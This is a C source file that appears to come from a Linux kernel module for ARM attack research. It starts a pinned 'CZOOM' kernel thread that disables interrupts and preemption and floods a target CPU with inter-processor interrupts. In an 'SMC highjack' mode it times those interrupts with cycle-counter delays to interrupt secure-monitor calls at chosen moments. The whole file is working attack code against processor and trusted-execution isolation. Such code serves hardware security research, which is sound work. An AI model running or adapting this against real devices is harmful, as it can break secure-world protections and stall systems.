#include "pp_module.h"
#include "../ppc/pp.h"
#include <linux/kthread.h>
#include <linux/delay.h>

//#include "../ppc/arm/arm_pmu.h"
extern void (*arch_send_call_function_single_ipi_p)(int cpu);
void disable_IRQ(unsigned int irq, int debug);
void enable_IRQ(unsigned int irq, int debug);

int czoom_thread_fun(void* arg_ptr){
    struct pp_module_s *ptr=arg_ptr;
    //SMC highjack mod
    size_t cnt;size_t stamp;
    arm_v8_timing_init();
    udelay(ptr->czoom_config.delay);
    preempt_disable();
    for(int i=0;i<7;i++){
        disable_IRQ(i,0);
    };
    disable_IRQ(23,0);

    if(ptr->pp_config.smcc_highjack){
        while(ptr->czoom_status==PP_ATTACK_WORKING){
            //if(local_arg.ptr)
            if(ptr->attack_status==PP_ATTACK_HIGHJACKED){
                //udelay(1);
                
                arch_send_call_function_single_ipi_p(ptr->czoom_config.target_cpu);
                ptr->attack_status=PP_ATTACK_HIGHJACKED_IRQ_SENT;

                while(ptr->attack_status==PP_ATTACK_HIGHJACKED_IRQ_SENT);;

                cnt=ptr->czoom_config.smcc_hj_period;
                //soft timer
                //while(cnt>0){asm volatile("nop");cnt--;}

                //pmcc timer
                stamp=arm_v8_get_timing();
                do{
                }while((arm_v8_get_timing()-stamp)<cnt);
            }
        }
    }else{//normal CZOOM mod
        while(ptr->czoom_status==PP_ATTACK_WORKING){

            arch_send_call_function_single_ipi_p(ptr->czoom_config.target_cpu);
        
            udelay(10);
        
        }
    }
    preempt_enable();
    for(int i=0;i<7;i++){
        enable_IRQ(i,0);
    };
    enable_IRQ(23,0);
    
    return 0;
}

void start_czoom_thread(struct pp_module_s* ptr){
    ptr->czoom_status=PP_ATTACK_WORKING;
    printk(KERN_INFO "PP_KERN_MODULE: starting CZOOM thread on cpu=%i target cpu=%i\n",
    ptr->czoom_config.running_cpu,ptr->czoom_config.target_cpu);
    kthread_run_on_cpu(czoom_thread_fun,ptr,
    ptr->czoom_config.running_cpu,"czoom_thread%u");
}

void stop_czoom_thread(struct pp_module_s* ptr){
    printk(KERN_INFO "PP_KERN_MODULE: stoping CZOOM thread\n");
    ptr->czoom_status=PP_ATTACK_STOPPED;
}